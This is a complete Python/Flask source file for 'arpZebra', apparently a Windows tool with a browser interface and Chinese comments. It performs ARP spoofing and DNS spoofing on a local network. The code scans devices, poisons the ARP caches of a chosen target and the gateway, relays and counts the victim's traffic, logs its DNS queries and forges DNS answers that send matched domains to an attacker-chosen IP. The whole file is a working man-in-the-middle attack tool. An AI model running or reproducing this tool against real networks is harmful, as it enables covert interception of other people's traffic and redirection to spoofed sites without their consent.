#!/usr/bin/env python3
"""
arzebra Web UI - ARP + DNS 欺骗工具（浏览器界面）

用法（管理员 PowerShell）:
  python arzebra_web.py

然后浏览器打开: http://127.0.0.1:5000
"""

import json
import os
import re
import subprocess
import sys
import threading
import time

from flask import Flask, jsonify, request, render_template_string
from scapy.all import (
    ARP, Ether, IP, UDP, DNS, DNSRR, srp, sendp, sniff,
)
from scapy.arch.windows import get_windows_if_list

app = Flask(__name__)

# ---------------- 全局状态 ----------------
S = {
    "iface_npf": None, "iface_desc": "", "my_mac": "", "my_ip": "",
    "gateway": "", "devices": [], "target": None, "target_mac": None,
    "gateway_mac": None, "running": False, "spoof_thread": None,
    "sniff_thread": None, "arp_tx": 0, "fwd": 0, "rx": 0,
    "bytes_in": 0, "bytes_out": 0, "dns_log": [], "dns_spoofed": 0,
    "dns_rules": [], "start_ts": 0, "last_error": "",
    "flow": [],   # 最近 60 秒流量
}
LOCK = threading.Lock()

VENDOR = {
    "F8-53-29": "Huawei", "00-50-56": "VMware", "00-0C-29": "VMware",
    "9C-C7-D3": "Realtek", "90-65-84": "Apple", "A4-50-46": "Apple",
    "8C-85-90": "Apple", "68-7D-00": "Cisco", "24-4B-FE": "Xiaomi",
    "64-09-80": "Xiaomi", "74-AC-B9": "Oppo", "38-BC-01": "Vivo",
    "D0-8A-F5": "Samsung", "58-44-98": "Samsung", "30-C5-99": "Realtek",
}


def vendor(mac):
    return VENDOR.get(mac[:8].upper().replace(":", "-"), "?")


def is_admin():
    try:
        import ctypes
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False


def list_ifaces():
    out = []
    try:
        for i in get_windows_if_list():
            guid, desc = i.get("guid", ""), i.get("description", "")
            mac, ips = i.get("mac", ""), i.get("ips", [])
            if not guid or not mac:
                continue
            if any(x in desc for x in ["LightWeight", "QoS Packet", "Filter Driver-0000", "WFP", "Wi-Fi Direct"]):
                continue
            v4 = [x for x in ips if ":" not in x and not x.startswith("169.254")]
            if not v4:
                continue
            out.append({"npf": f"\\Device\\NPF_{guid}", "desc": desc, "mac": mac, "ip": v4[0]})
    except Exception:
        pass
    return out


def get_gateway(alias="WLAN"):
    """只从 WLAN 网卡读取网关，避免取到 VPN 的"""
    try:
        cmd = ('powershell -NoProfile -Command '
               '"(Get-NetIPConfiguration -InterfaceAlias \'%s\').'
               'IPv4DefaultGateway.NextHop"' % alias)
        out = subprocess.check_output(cmd, shell=True, timeout=15)
        txt = ""
        for enc in ("utf-8", "gbk", "latin-1"):
            try:
                txt = out.decode(enc)
                break
            except Exception:
                continue
        for line in txt.splitlines():
            line = line.strip()
            if re.match(r"^\d{1,3}(\.\d{1,3}){3}$", line):
                return line
    except Exception:
        pass
    try:
        out = subprocess.check_output("ipconfig", shell=True).decode("gbk", errors="replace")
        for b in out.split("\n\n"):
            if alias in b or "Wi-Fi" in b or "无线" in b:
                for line in b.splitlines():
                    if "默认网关" in line or "Default Gateway" in line:
                        m = re.search(r"(\d{1,3}(?:\.\d{1,3}){3})", line)
                        if m:
                            return m.group(1)
    except Exception:
        pass
    return None


# ---------------- 核心逻辑 ----------------

def resolve_mac(npf, ip, retries=3):
    for _ in range(retries):
        try:
            ans, _u = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                          iface=npf, timeout=2, verbose=0)
            for _s, r in ans:
                return r.hwsrc
        except Exception as e:
            with LOCK:
                S["last_error"] = str(e)[:60]
        time.sleep(0.3)
    return None


def spoof_loop():
    while S["running"]:
        try:
            p1 = Ether(dst=S["target_mac"]) / ARP(
                op=2, psrc=S["gateway"], hwsrc=S["my_mac"],
                pdst=S["target"], hwdst=S["target_mac"])
            p2 = Ether(dst=S["gateway_mac"]) / ARP(
                op=2, psrc=S["target"], hwsrc=S["my_mac"],
                pdst=S["gateway"], hwdst=S["gateway_mac"])
            sendp([p1, p2], iface=S["iface_npf"], verbose=0)
            with LOCK:
                S["arp_tx"] += 2
        except Exception as e:
            with LOCK:
                S["last_error"] = str(e)[:60]
        time.sleep(1.5)


def match_dns(qname):
    for rx, addr, pat in S["dns_rules"]:
        if rx.search(qname):
            return addr
    return None


def dns_reply(pkt, qname, fake_ip):
    try:
        resp = (Ether(src=pkt[Ether].dst, dst=pkt[Ether].src) /
                IP(src=pkt[IP].dst, dst=pkt[IP].src) /
                UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) /
                DNS(id=pkt[DNS].id, qr=1, aa=1, rd=1, ra=1, qd=pkt[DNS].qd,
                    an=DNSRR(rrname=qname, type="A", ttl=30, rdata=fake_ip)))
        sendp(resp, iface=S["iface_npf"], verbose=0)
        with LOCK:
            S["dns_spoofed"] += 1
    except Exception as e:
        with LOCK:
            S["last_error"] = f"dns:{str(e)[:40]}"


def sniff_loop():
    def handle(pkt):
        if not S["running"]:
            return
        try:
            if Ether not in pkt or IP not in pkt:
                return
            if pkt[Ether].dst.lower() != S["my_mac"].lower():
                return
            size = len(pkt)
            src, dst = pkt[IP].src, pkt[IP].dst
            with LOCK:
                S["rx"] += 1
                S["flow"].append((time.time(), size))
                if len(S["flow"]) > 2000:
                    S["flow"] = S["flow"][-2000:]
                if src == S["target"]:
                    S["bytes_out"] += size
                else:
                    S["bytes_in"] += size

            if DNS in pkt and pkt[DNS].qr == 0 and pkt[DNS].qd:
                try:
                    qn = pkt[DNS].qd.qname.decode(errors="replace").rstrip(".")
                except Exception:
                    qn = ""
                if qn:
                    with LOCK:
                        S["dns_log"].append({"t": time.strftime("%H:%M:%S"), "q": qn})
                        if len(S["dns_log"]) > 500:
                            S["dns_log"] = S["dns_log"][-500:]
                    fake = match_dns(qn)
                    if fake:
                        dns_reply(pkt, pkt[DNS].qd.qname, fake)
                        return

            if src == S["target"]:
                fwd = Ether(src=S["my_mac"], dst=S["gateway_mac"]) / pkt[IP]
            elif dst == S["target"]:
                fwd = Ether(src=S["my_mac"], dst=S["target_mac"]) / pkt[IP]
            else:
                return
            sendp(fwd, iface=S["iface_npf"], verbose=0)
            with LOCK:
                S["fwd"] += 1
        except Exception:
            pass

    try:
        sniff(iface=S["iface_npf"], prn=handle, store=False,
              filter=f"host {S['target']}", timeout=7200)
    except Exception as e:
        with LOCK:
            S["last_error"] = f"sniff:{str(e)[:50]}"


def restore_arp():
    if not S["target_mac"] or not S["gateway_mac"]:
        return
    try:
        p1 = Ether(dst=S["target_mac"]) / ARP(
            op=2, psrc=S["gateway"], hwsrc=S["gateway_mac"],
            pdst=S["target"], hwdst=S["target_mac"])
        p2 = Ether(dst=S["gateway_mac"]) / ARP(
            op=2, psrc=S["target"], hwsrc=S["target_mac"],
            pdst=S["gateway"], hwdst=S["gateway_mac"])
        for _ in range(5):
            sendp([p1, p2], iface=S["iface_npf"], verbose=0)
            time.sleep(0.2)
    except Exception:
        pass


# ---------------- 路由 ----------------

@app.route("/")
def index():
    return render_template_string(PAGE)


@app.route("/api/ifaces")
def api_ifaces():
    return jsonify(list_ifaces())


@app.route("/api/select", methods=["POST"])
def api_select():
    d = request.json
    S["iface_npf"] = d["npf"]
    S["iface_desc"] = d["desc"]
    S["my_mac"] = d["mac"]
    S["my_ip"] = d["ip"]
    S["gateway"] = get_gateway() or ""
    return jsonify({"ok": True, "gateway": S["gateway"], "my_ip": S["my_ip"]})


@app.route("/api/scan", methods=["POST"])
def api_scan():
    if not S["iface_npf"]:
        return jsonify({"error": "未选网卡"}), 400
    d = request.get_json(silent=True) or {}
    seg = d.get("seg") or ".".join(S["my_ip"].split(".")[:3]) + ".0/24"
    seg = seg.strip()

    # 先解析网关 MAC（用于过滤代答）
    gw_mac = S.get("gateway_mac")
    if not gw_mac and S.get("gateway"):
        gw_mac = resolve_mac(S["iface_npf"], S["gateway"], retries=2)
        S["gateway_mac"] = gw_mac
    gw_mac = (gw_mac or "").lower()

    try:
        ans, _u = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=seg),
                      iface=S["iface_npf"], timeout=4, verbose=0)
    except Exception as e:
        return jsonify({"error": str(e)[:100]}), 500

    real, spoofed = [], 0
    for _s, r in ans:
        mac = r.hwsrc.lower()
        if gw_mac and mac == gw_mac:
            spoofed += 1
            continue
        note = ""
        if r.psrc == S["my_ip"]:
            note = "本机"
        elif r.psrc == S["gateway"]:
            note = "网关"
        real.append({"ip": r.psrc, "mac": r.hwsrc, "vendor": vendor(r.hwsrc), "note": note})

    real.sort(key=lambda x: tuple(int(p) for p in x["ip"].split(".")))
    S["devices"] = real
    return jsonify({"devices": real, "scanned": seg,
                    "total": len(ans), "spoofed": spoofed})


@app.route("/api/probe", methods=["POST"])
def api_probe():
    """探测单个 IP 的真实 MAC（绕过网关代答干扰）"""
    ip = request.json.get("ip", "").strip()
    if not ip or not S["iface_npf"]:
        return jsonify({"error": "参数缺失"}), 400
    mac = resolve_mac(S["iface_npf"], ip, retries=2)
    if not mac:
        return jsonify({"error": f"{ip} 无 ARP 响应（可能离线）"}), 404
    return jsonify({"ip": ip, "mac": mac, "vendor": vendor(mac),
                    "is_gateway": bool(S.get("gateway_mac")) and
                                  mac.lower() == (S["gateway_mac"] or "").lower()})


@app.route("/api/dns", methods=["POST"])
def api_dns():
    text = request.json.get("text", "")
    rules = []
    cur = {}
    for line in text.splitlines():
        s = line.strip()
        if not s or s.startswith("#"):
            continue
        if s.startswith("- "):
            if cur.get("match") and cur.get("address"):
                try:
                    rules.append([re.compile(cur["match"]), cur["address"], cur["match"]])
                except re.error:
                    pass
            cur = {}
            s = s[2:].strip()
        if ":" in s:
            k, v = s.split(":", 1)
            k, v = k.strip().lower(), v.strip().strip('"').strip("'")
            if k in ("match", "domain"):
                cur["match"] = v
            elif k in ("address", "ip"):
                cur["address"] = v
    if cur.get("match") and cur.get("address"):
        try:
            rules.append([re.compile(cur["match"]), cur["address"], cur["match"]])
        except re.error:
            pass
    S["dns_rules"] = rules
    return jsonify({"count": len(rules)})


@app.route("/api/start", methods=["POST"])
def api_start():
    if not S["iface_npf"]:
        return jsonify({"error": "未选网卡"}), 400
    t = request.json.get("target")
    if not t:
        return jsonify({"error": "未选目标"}), 400
    if t == S["gateway"]:
        return jsonify({"error": "禁止打网关"}), 400
    if t == S["my_ip"]:
        return jsonify({"error": "禁止打本机"}), 400
    if t.endswith(".255") or t.endswith(".0"):
        return jsonify({"error": "广播地址"}), 400

    S["target"] = t
    S["target_mac"] = resolve_mac(S["iface_npf"], t)
    if not S["target_mac"]:
        return jsonify({"error": f"目标 {t} 无 ARP 响应"}), 500
    S["gateway_mac"] = resolve_mac(S["iface_npf"], S["gateway"])
    if not S["gateway_mac"]:
        return jsonify({"error": f"网关 {S['gateway']} 无响应"}), 500

    S["arp_tx"] = S["fwd"] = S["rx"] = 0
    S["bytes_in"] = S["bytes_out"] = 0
    S["dns_spoofed"] = 0
    S["dns_log"] = []
    S["flow"] = []
    S["start_ts"] = time.time()
    S["running"] = True

    threading.Thread(target=spoof_loop, daemon=True).start()
    threading.Thread(target=sniff_loop, daemon=True).start()

    return jsonify({"ok": True, "target_mac": S["target_mac"], "gateway_mac": S["gateway_mac"]})


@app.route("/api/stop", methods=["POST"])
def api_stop():
    S["running"] = False
    restore_arp()
    return jsonify({"ok": True})


@app.route("/api/stats")
def api_stats():
    now = time.time()
    # 最近 30 秒每秒流量
    buckets = [0] * 30
    with LOCK:
        for ts, sz in S["flow"]:
            idx = int(now - ts)
            if 0 <= idx < 30:
                buckets[29 - idx] += sz
        rule_list = [{"pattern": p, "address": a} for _r, a, p in S["dns_rules"]]
        return jsonify({
            "running": S["running"],
            "target": S["target"],
            "target_mac": S["target_mac"],
            "gateway": S["gateway"],
            "gateway_mac": S["gateway_mac"],
            "my_ip": S["my_ip"],
            "my_mac": S["my_mac"],
            "iface": S["iface_desc"],
            "arp_tx": S["arp_tx"],
            "fwd": S["fwd"],
            "rx": S["rx"],
            "bytes_in": S["bytes_in"],
            "bytes_out": S["bytes_out"],
            "dns_spoofed": S["dns_spoofed"],
            "dns_log": S["dns_log"][-30:][::-1],
            "dns_rules": rule_list,
            "elapsed": int(now - S["start_ts"]) if S["start_ts"] else 0,
            "flow": buckets,
            "last_error": S["last_error"],
        })


# ---------------- 前端 ----------------

PAGE = r"""
<!DOCTYPE html>
<html lang="zh">
<head>
<meta charset="utf-8">
<title>arpZebra</title>
<style>
:root{--bg:#0d1117;--panel:#161b22;--border:#30363d;--fg:#e6edf3;--dim:#8b949e;
      --green:#3fb950;--yellow:#d29922;--red:#f85149;--blue:#58a6ff;--purple:#bc8cff}
*{box-sizing:border-box;margin:0;padding:0}
body{background:var(--bg);color:var(--fg);font:14px/1.5 "Consolas","Monaco",monospace;padding:16px}
h1{font-size:16px;color:var(--green);margin-bottom:12px;letter-spacing:2px}
h1 span{color:var(--dim);font-size:12px;font-weight:normal;margin-left:8px}
.grid{display:grid;grid-template-columns:340px 1fr;gap:12px}
.panel{background:var(--panel);border:1px solid var(--border);border-radius:6px;padding:12px}
.panel h2{font-size:12px;color:var(--blue);margin-bottom:8px;text-transform:uppercase;letter-spacing:1px}
.row{display:flex;justify-content:space-between;padding:3px 0;font-size:13px}
.row .k{color:var(--dim)}
select,button,textarea{background:var(--bg);color:var(--fg);border:1px solid var(--border);
  border-radius:4px;padding:6px 8px;font:inherit;font-size:13px}
select{width:100%;margin-bottom:8px}
button{cursor:pointer;transition:.15s}
button:hover{border-color:var(--blue)}
button.primary{background:#238636;border-color:#2ea043;color:#fff;font-weight:bold}
button.danger{background:#da3633;border-color:#f85149;color:#fff;font-weight:bold}
button:disabled{opacity:.4;cursor:not-allowed}
table{width:100%;border-collapse:collapse;font-size:12px}
th{text-align:left;color:var(--dim);font-weight:normal;padding:4px;border-bottom:1px solid var(--border);font-size:11px}
td{padding:4px;border-bottom:1px solid #21262d}
tr:hover{background:#1c2128;cursor:pointer}
tr.sel{background:#1f6feb33}
.stat-big{font-size:22px;color:var(--green);font-weight:bold}
.mono{font-family:monospace;font-size:11px;color:var(--dim)}
canvas{width:100%;height:60px;display:block}
.tag{display:inline-block;padding:1px 6px;border-radius:3px;font-size:10px;background:#1f6feb33;color:var(--blue)}
.tag.gw{background:#d2992233;color:var(--yellow)}
.tag.me{background:#3fb95033;color:var(--green)}
#dnsList{max-height:200px;overflow-y:auto;font-size:12px}
#dnsList div{display:flex;justify-content:space-between;padding:2px 0;border-bottom:1px solid #21262d}
.hit{color:var(--green)}
.pass{color:var(--dim)}
.warn{color:var(--red);font-size:12px;margin-top:8px}
</style>
</head>
<body>
<h1>arpZebra <span>ARP + DNS MITM</span></h1>

<div class="grid">
  <!-- 左侧 -->
  <div>
    <div class="panel" style="margin-bottom:12px">
      <h2>网卡</h2>
      <select id="ifaceSel"></select>
      <div class="row"><span class="k">本机 IP</span><span id="myIp">-</span></div>
      <div class="row"><span class="k">网关</span><span id="gw">-</span></div>
      <div class="row"><span class="k">MAC</span><span class="mono" id="myMac">-</span></div>
    </div>

    <div class="panel">
      <h2>目标（推荐手动输入）</h2>
      <div style="display:flex;gap:6px;margin-bottom:8px">
        <input id="manualIp" placeholder="192.168.1.100" style="flex:1;background:#0d1117;color:#e6edf3;border:1px solid #30363d;border-radius:4px;padding:6px 8px;font:inherit;font-size:13px">
        <button id="probeBtn">探测</button>
      </div>
      <div id="probeResult" style="font-size:12px;margin-bottom:10px;color:#8b949e">输入手机/电脑的 IP，点探测</div>

      <h2 style="margin-top:12px">扫描（自动过滤网关代答）</h2>
      <div style="display:flex;gap:6px;margin-bottom:8px">
        <input id="scanSeg" placeholder="192.168.1.0/24" style="flex:1;background:#0d1117;color:#e6edf3;border:1px solid #30363d;border-radius:4px;padding:6px 8px;font:inherit;font-size:13px">
        <button id="scanBtn">扫描</button>
      </div>
      <div id="scanInfo" style="font-size:11px;color:#8b949e;margin-bottom:6px">留空 = 扫自己所在 /24</div>
      <div style="max-height:300px;overflow-y:auto">
        <table><thead><tr><th>IP</th><th>MAC</th><th>厂商</th></tr></thead>
        <tbody id="devBody"><tr><td colspan="3" style="color:#8b949e;text-align:center">未扫描</td></tr></tbody></table>
      </div>
    </div>
  </div>

  <!-- 右侧 -->
  <div>
    <div class="panel" style="margin-bottom:12px">
      <h2>状态</h2>
      <div style="display:flex;gap:16px;align-items:center;margin-bottom:10px">
        <div><div class="stat-big" id="elapsed">00:00:00</div><div class="mono">运行时间</div></div>
        <div><div class="stat-big" id="rxBig">0</div><div class="mono">捕获包</div></div>
        <div><div class="stat-big" id="fwdBig">0</div><div class="mono">已转发</div></div>
        <div><div class="stat-big" id="dnsBig">0</div><div class="mono">DNS伪造</div></div>
        <div style="margin-left:auto">
          <button class="primary" id="startBtn">▶ 开始</button>
          <button class="danger" id="stopBtn" disabled>■ 停止</button>
        </div>
      </div>
      <canvas id="flowChart"></canvas>
      <div class="row"><span class="k">目标</span><span id="targetInfo">-</span></div>
      <div class="row"><span class="k">目标 MAC</span><span class="mono" id="targetMac">-</span></div>
      <div class="row"><span class="k">流量 出/入</span><span id="bytesInfo">-</span></div>
      <div class="warn" id="errBox"></div>
    </div>

    <div class="panel" style="margin-bottom:12px">
      <h2>DNS 规则</h2>
      <textarea id="dnsText" rows="5" style="width:100%" placeholder="dns:
  - match: &quot;.*\.baidu\.com&quot;
    address: 192.168.1.100"></textarea>
      <div style="margin-top:8px;display:flex;gap:8px;align-items:center">
        <button id="dnsBtn">应用规则</button>
        <span class="mono" id="dnsCount">0 条</span>
      </div>
    </div>

    <div class="panel">
      <h2>实时 DNS 查询</h2>
      <div id="dnsList"><div style="color:#8b949e">等待...</div></div>
    </div>
  </div>
</div>

<script>
let devices = [], selected = null, ifaceData = null;

const $ = id => document.getElementById(id);

async function loadIfaces(){
  const r = await fetch('/api/ifaces');
  const list = await r.json();
  const sel = $('ifaceSel');
  sel.innerHTML = '';
  list.forEach((x,i)=>{
    const o = document.createElement('option');
    o.value = i; o.textContent = x.desc + '  (' + x.ip + ')';
    sel.appendChild(o);
  });
  if(list.length){
    ifaceData = list[0];
    await selectIface();
  }
}

async function selectIface(){
  const i = parseInt($('ifaceSel').value) || 0;
  const r0 = await fetch('/api/ifaces');
  const list = await r0.json();
  ifaceData = list[i];
  const r = await fetch('/api/select',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(ifaceData)});
  const d = await r.json();
  $('myIp').textContent = d.my_ip;
  $('gw').textContent = d.gateway;
  $('myMac').textContent = ifaceData.mac;
}

$('ifaceSel').onchange = selectIface;

$('probeBtn').onclick = async ()=>{
  const ip = $('manualIp').value.trim();
  if(!ip){ alert('请输入目标 IP'); return; }
  $('probeBtn').disabled = true; $('probeBtn').textContent = '探测中';
  $('probeResult').innerHTML = '<span style="color:#d29922">探测中...</span>';
  try{
    const r = await fetch('/api/probe',{method:'POST',headers:{'Content-Type':'application/json'},
      body:JSON.stringify({ip:ip})});
    const d = await r.json();
    if(d.error){
      $('probeResult').innerHTML = '<span style="color:#f85149">' + d.error + '</span>';
      return;
    }
    selected = d.ip;
    const isGW = d.is_gateway;
    const warn = isGW ? ' <span style="color:#d29922">[网关MAC-可能代答]</span>' : '';
    $('probeResult').innerHTML =
      `<span style="color:#3fb950">✓ ${d.ip}</span>  <span class="mono">${d.mac}</span>  ${d.vendor}${warn}` +
      `<br><span style="color:#3fb950">已设为目标，可以点「▶ 开始」</span>`;
  } finally {
    $('probeBtn').disabled = false; $('probeBtn').textContent = '探测';
  }
};

$('scanBtn').onclick = async ()=>{
  $('scanBtn').disabled = true; $('scanBtn').textContent = '扫描中...';
  $('scanInfo').innerHTML = '<span style="color:#d29922">扫描中，约 5 秒...</span>';
  try{
    const seg = $('scanSeg').value.trim();
    const r = await fetch('/api/scan',{method:'POST',headers:{'Content-Type':'application/json'},
      body:JSON.stringify({seg: seg || null})});
    const d = await r.json();
    if(d.error){ $('scanInfo').innerHTML = '<span style="color:#f85149">' + d.error + '</span>'; return; }
    devices = d.devices;
    $('scanInfo').innerHTML =
      `扫描 ${d.scanned} · 响应 ${d.total} 个 · 过滤网关代答 ${d.spoofed} 个 · <span style="color:#3fb950">真实 ${devices.length} 台</span>`;
    const tb = $('devBody'); tb.innerHTML = '';
    if(!devices.length){
      tb.innerHTML = '<tr><td colspan="3" style="color:#f85149;text-align:center">无真实设备（全被网关代答）</td></tr>';
      return;
    }
    const gw = $('gw').textContent;
    devices.forEach(dv=>{
      const tr = document.createElement('tr');
      let tag = '';
      if(dv.note==='网关') tag = '<span class="tag gw">网关</span>';
      else if(dv.note==='本机') tag = '<span class="tag me">本机</span>';
      tr.innerHTML = `<td>${dv.ip}</td><td class="mono">${dv.mac}</td><td>${tag}${dv.vendor}</td>`;
      tr.onclick = ()=>{
        if(dv.note==='网关'||dv.note==='本机'){ alert('不能选网关或本机'); return; }
        document.querySelectorAll('#devBody tr').forEach(x=>x.classList.remove('sel'));
        tr.classList.add('sel'); selected = dv.ip;
        $('manualIp').value = dv.ip;
      };
      tb.appendChild(tr);
    });
  } finally {
    $('scanBtn').disabled = false; $('scanBtn').textContent = '扫描局域网';
  }
};

$('dnsBtn').onclick = async ()=>{
  const r = await fetch('/api/dns',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify({text:$('dnsText').value})});
  const d = await r.json();
  $('dnsCount').textContent = d.count + ' 条规则';
};

$('startBtn').onclick = async ()=>{
  if(!selected){ alert('请先扫描并点选目标设备'); return; }
  $('startBtn').disabled = true;
  const r = await fetch('/api/start',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify({target:selected})});
  const d = await r.json();
  if(d.error){ alert(d.error); $('startBtn').disabled = false; return; }
  $('stopBtn').disabled = false;
};

$('stopBtn').onclick = async ()=>{
  await fetch('/api/stop',{method:'POST'});
  $('stopBtn').disabled = true; $('startBtn').disabled = false;
};

function fmt(n){ return n>1048576 ? (n/1048576).toFixed(1)+' MB' : (n/1024).toFixed(1)+' KB'; }
function hms(s){ const h=(s/3600|0).toString().padStart(2,'0'),m=(s%3600/60|0).toString().padStart(2,'0'),x=(s%60).toString().padStart(2,'0'); return h+':'+m+':'+x; }

function drawFlow(arr){
  const c = $('flowChart'), ctx = c.getContext('2d');
  const w = c.width = c.clientWidth, h = c.height = 60;
  ctx.clearRect(0,0,w,h);
  const max = Math.max(1, ...arr);
  ctx.strokeStyle = '#3fb950'; ctx.lineWidth = 1.5; ctx.beginPath();
  arr.forEach((v,i)=>{
    const x = i/(arr.length-1)*w, y = h - (v/max)*(h-8) - 2;
    i? ctx.lineTo(x,y) : ctx.moveTo(x,y);
  });
  ctx.stroke();
  ctx.fillStyle = '#3fb95022'; ctx.lineTo(w,h); ctx.lineTo(0,h); ctx.fill();
}

async function poll(){
  try{
    const r = await fetch('/api/stats');
    const d = await r.json();
    $('elapsed').textContent = hms(d.elapsed);
    $('rxBig').textContent = d.rx;
    $('fwdBig').textContent = d.fwd;
    $('dnsBig').textContent = d.dns_spoofed;
    $('targetInfo').textContent = d.target || '-';
    $('targetMac').textContent = d.target_mac || '-';
    $('bytesInfo').textContent = fmt(d.bytes_out) + ' / ' + fmt(d.bytes_in);
    $('errBox').textContent = d.last_error || '';
    drawFlow(d.flow || []);
    if(d.running){ $('stopBtn').disabled = false; }
    const dl = $('dnsList');
    if(d.dns_log && d.dns_log.length){
      dl.innerHTML = d.dns_log.map(x=>{
        const hit = (d.dns_rules||[]).some(r=>new RegExp(r.pattern).test(x.q));
        return `<div><span class="mono">${x.t}</span><span class="${hit?'hit':'pass'}">${x.q}${hit?' ✓':' '}</span></div>`;
      }).join('');
    }
    if((d.dns_rules||[]).length !== undefined){
      $('dnsCount').textContent = (d.dns_rules||[]).length + ' 条规则';
    }
  }catch(e){}
}

loadIfaces();
setInterval(poll, 1000);
</script>
</body>
</html>
"""

if __name__ == "__main__":
    if not is_admin():
        print("[!] 需要管理员权限：右键 PowerShell -> 以管理员身份运行")
        sys.exit(1)
    print("=" * 50)
    print("  arpZebra Web UI")
    print("  浏览器打开: http://127.0.0.1:5000")
    print("  Ctrl+C 停止")
    print("=" * 50)
    try:
        app.run(host="127.0.0.1", port=5000, debug=False, threaded=True)
    except KeyboardInterrupt:
        S["running"] = False
        restore_arp()
        print("\n已停止并恢复")
